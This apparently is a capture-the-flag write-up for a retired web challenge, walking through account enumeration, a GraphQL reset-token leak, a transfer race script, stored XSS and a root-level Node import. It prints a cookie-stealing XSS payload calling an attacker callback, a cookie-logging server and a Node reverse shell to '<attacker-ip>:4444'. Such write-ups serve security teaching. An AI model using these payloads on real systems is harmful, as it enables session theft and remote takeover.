---
title: BlackWall ACT II Reboot
date: 2026-12-13
description: A GraphQL password-reset flaw, transfer race, stored XSS, stolen operator session, and Node config-import execution lead to root.
kind: challenge
category: web
platform: blackwall
difficulty: hard
retired: true
draft: false
tags: [ctf, web, graphql, account-enumeration, password-reset, race-condition, stored-xss, session-hijacking, nodejs, privilege-escalation]
map:
  - { node: "attacker", detail: "BlackWall ACT II Reboot", as: attacker }
  - { node: "login", detail: "valid handles are distinguishable", as: foothold, via: "account enumeration" }
  - { node: "GraphQL", detail: "reset mutation leaks a usable token", as: user, via: "broken password reset" }
  - { node: "market", detail: "concurrent transfers over-credit the receiver", as: svc, via: "race condition" }
  - { node: "review", detail: "operator bot executes stored XSS", as: user, via: "session theft" }
  - { node: "sysop", detail: "operator session reaches the import route", as: user, via: "session hijacking" }
  - { node: "root", detail: "uploaded Node config executes a shell", as: root, via: "Node config import" }
mapcaption: "Login responses enumerate runners, and GraphQL password-reset mutations expose reset tokens. A transfer race funds a review that executes stored XSS in the operator bot. The stolen operator session reaches the sysop import route, where uploaded Node code executes as root."
---

BlackWall ACT II Reboot starts with the rebooted Bazaar under new management.
The old negative transfer issue is gone, but the new application still exposes
several trust boundaries that can be chained into root command execution.

Passwords, reset tokens, session cookies, and the final flag are redacted.

Continue the trilogy with
[BlackWall ACT III: The Voice Pattern](../blackwall-act-iii/).

## Recon

The rebooted login page presents a closed registration system and tells runners
to contact the operator for password recovery.

![BlackWall Bazaar reboot login page](intro.png)

The login response can still distinguish a missing runner from a valid runner.
An invalid handle gets "no such runner on this node," while a valid handle with
the wrong password gets "wrong passphrase."

![A missing handle is reported as no such runner](invalid-user.png)

![A valid handle is reported as a wrong passphrase](valid-user.png)

That difference is account enumeration. It lets an attacker determine whether
a handle exists before attempting a takeover.

## GraphQL Password Reset

The login page sends requests to `/graphql`. The endpoint exposes GraphQL
introspection, and the browser request shows a JSON GraphQL payload.

![The login request is sent to the GraphQL endpoint](graphql-request.png)

![The GraphQL request contains login variables](graphql-payload.png)

Introspection of the mutation type reveals three operations:

```text
login
requestPasswordReset
resetPassword
```

The login page says password reset is disabled, but the mutation remains
available. The `requestPasswordReset` mutation accepts a handle and returns a
`ResetTicket` object containing the handle, token, and status.

```sh
query {
  __type(name: "ResetTicket") {
    kind
    name
    fields {
      name
      type {
        kind
        name
        ofType {
          kind
          name
        }
      }
    }
  }
}
```

The result shows that `ResetTicket` contains `handle`, `token`, and `status`.
This is the central flaw: the reset token is returned to the caller instead of
being delivered only to the account owner through a trusted channel.

I requested a reset ticket for the known `v3ndetta` handle:

```sh
mutation {
  requestPasswordReset(handle: "v3ndetta") {
    handle
    token
    status
  }
}
```

The response contained a usable token. I passed that token to
`resetPassword` with a new password:

```sh
mutation {
  resetPassword(
    token: "<redacted>"
    newPassword: "<redacted>"
  )
}
```

The response confirmed that the password was updated. The mutation accepted the
reset token directly, so no second factor or operator approval was required.

Logging in with the new password opens the rebooted Bazaar:

![The rebooted Bazaar after taking over v3ndetta](reboot-market.png)

The same GraphQL login mutation can also authenticate the account, but the
browser login flow was enough to establish the session.

## Finding Another Account

The old negative wire transfer is patched. The account has only a small balance,
so the next goal is to obtain enough eddies to buy an item that opens review
functionality.

The Find Runner search now performs a substring search instead of requiring an
exact handle. Searching for `v` lists `v3ndetta`, `vandal_k`, and `sh1v`.
Searching other substrings reveals `ph4nt0m`, an older migrated account that
does not appear on the top-runners board or in the normal market listing.

I used the same reset mutation for `ph4nt0m`. The returned token reset that
account's password, giving me a second session. A normal transfer from
`ph4nt0m` to `v3ndetta` then moved the starting balance back to the first
account.

The other accounts in the migration data appeared to require hardware keys,
but `ph4nt0m` did not. The password-reset flaw therefore bypassed the intended
account protection for this one migrated user.

## The Transfer Race

The normal transfer endpoint is `/transfer`. The notes and source helper
program show that it accepts `to` and `amount` as form fields. The server
updates both the sender and receiver balances, but the operation is not
protected by a transaction or a compare-and-set balance update.

I logged in as `v3ndetta`, preserved the session cookie, and launched 20
concurrent transfers to `ph4nt0m`:

```go
form := url.Values{
    "to":     {"ph4nt0m"},
    "amount": {"80"},
}

for i := 0; i < 20; i++ {
    go func() {
        req, _ := http.NewRequest(
            "POST",
            "http://localhost:8082/transfer",
            strings.NewReader(form.Encode()),
        )
        req.Header.Set(
            "Content-Type",
            "application/x-www-form-urlencoded",
        )
        resp, err := c.Do(req)
        // Check the response status.
    }()
}
```

The requests are intentionally concurrent. Each request reads the sender's
balance before the other requests commit their deductions, so the sender can
appear to have enough funds for multiple transfers. The receiver increments
are also applied independently. The race therefore over-credits `ph4nt0m`
without the same number of deductions from `v3ndetta`.

The resulting balance was enough to buy the `Overheat` quickhack. The product
page shows that it was acquired and that the account has a usable balance.

![The Overheat quickhack was acquired after the race](overheat.png)

The purchase opens a review form. The review is the next boundary because it
is rendered for a bot that visits the market after a review is submitted.

## Stored XSS and Session Theft

The review form accepts text and displays it in the review list. I submitted a
stored XSS payload that creates an image request to my callback server:

![The review form accepts a runner's text](review.png)

```sh
<img src=x onerror="new Image().src='http://<attacker-ip>:8080/?c='+encodeURIComponent(document.cookie)">
```

The payload is stored in the review and is later rendered by the operator bot.
The `onerror` handler runs because the `src=x` image fails to load. It reads
`document.cookie` and sends the cookie to the attacker-controlled callback.

![The stored XSS payload appears in the review list](stored-xss.png)

The callback server logs incoming query parameters:

```go
http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
    if cookie := r.URL.Query().Get("c"); cookie != "" {
        log.Printf("COOKIE remote=%s value=%q", r.RemoteAddr, cookie)
    }

    w.WriteHeader(http.StatusOK)
    fmt.Fprintf(w, "OK")
})
```

When the operator bot visited the review, the callback received the bot's
session cookie. The cookie value is redacted here.

![The callback server receives the operator session cookie](callback-cookie.png)

The cookie was not HttpOnly, so JavaScript could read it. I replaced my browser
session with the captured `bw2.sid` value and reloaded the Bazaar. The
application then treated me as the operator account.

## Operator Session and Root

The operator session exposes the `/sysop` route. The dashboard includes a
`RUN IMPORT` form for uploading a JSON configuration file.

![The operator session reaches the sysop dashboard](sysop-dashboard.png)

The import flow accepts an uploaded file and runs it in the Node application.
The evidence's `test.json.js` payload is a JavaScript IIFE that starts
`/bin/sh`, creates a TCP socket, and pipes the shell's standard input and
output through that socket:

```js
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(4444, "<attacker-ip>", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/;
})();
```

The `return /a/` prevents the application form from crashing when it evaluates
the uploaded file. The Node process is running as root, so the spawned shell
also has root privileges.

![The sysop import route accepts the uploaded config](import-config.png)

The listener receives the reverse shell:

```sh
nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received from <target-ip>

id
uid=0(root) gid=0(root) groups=0(root)

ls -la /flag.txt
cat /flag.txt
```

The final flag is redacted. Submitting it completes ACT II.

## Easter Eggs

The rebooted Bazaar has a few in-world jokes that are separate from the exploit
chain. The market chatter references the previous Act: new management says a
runner cracked the operator wide open, took everything, and left for good.

### Jonathan_Junk_Runner

The `Jonathan_Junk_Runner` account is another hidden Easter-egg target. The
same GraphQL password-reset flaw can take over that account, giving access to
its market session.

### Operator's Black Card

Repeatedly transfer eddies back and forth between `v3ndetta` and `ph4nt0m`
until the balance reaches 1 trillion eddies. Then navigate to `/ware/1337` and klep it. This unlocks the Operator's Black Card, which provides infinite eddies at the hidden market endpoint.

### The l_4mp Dethrone Flag

The sysop import route can read the flag through the uploaded Node configuration.
Reading it through the import flow receives the `l_4mp dethrone` flag. The flag
value is redacted here.

The market also has a hidden "scam" result. It presents the runner as having
been robbed, with a `Domination Junk Runner` page and the line
"YOU GOT SCAMMED, CHOOM." Finding this hidden result unlocks an additional flag.
The flag is redacted here.

![The hidden scam result](scam.png)

## Notes

- The GraphQL endpoint is not protected by the UI text that says password reset
  is disabled. Introspection and the mutation are reachable directly.
- The reset mutation returns the token to the caller, which turns password reset
  into account takeover.
- The transfer race is a lost-update issue. Concurrent requests can read the
  same sender balance and independently increment the receiver.
- The stored XSS executes in the operator bot, not merely in the user's browser.
  The bot's session cookie is the sensitive value that crosses the trust
  boundary.
- The sysop import route executes uploaded Node code. The reverse-shell payload
  runs as root because the Node application process is root.
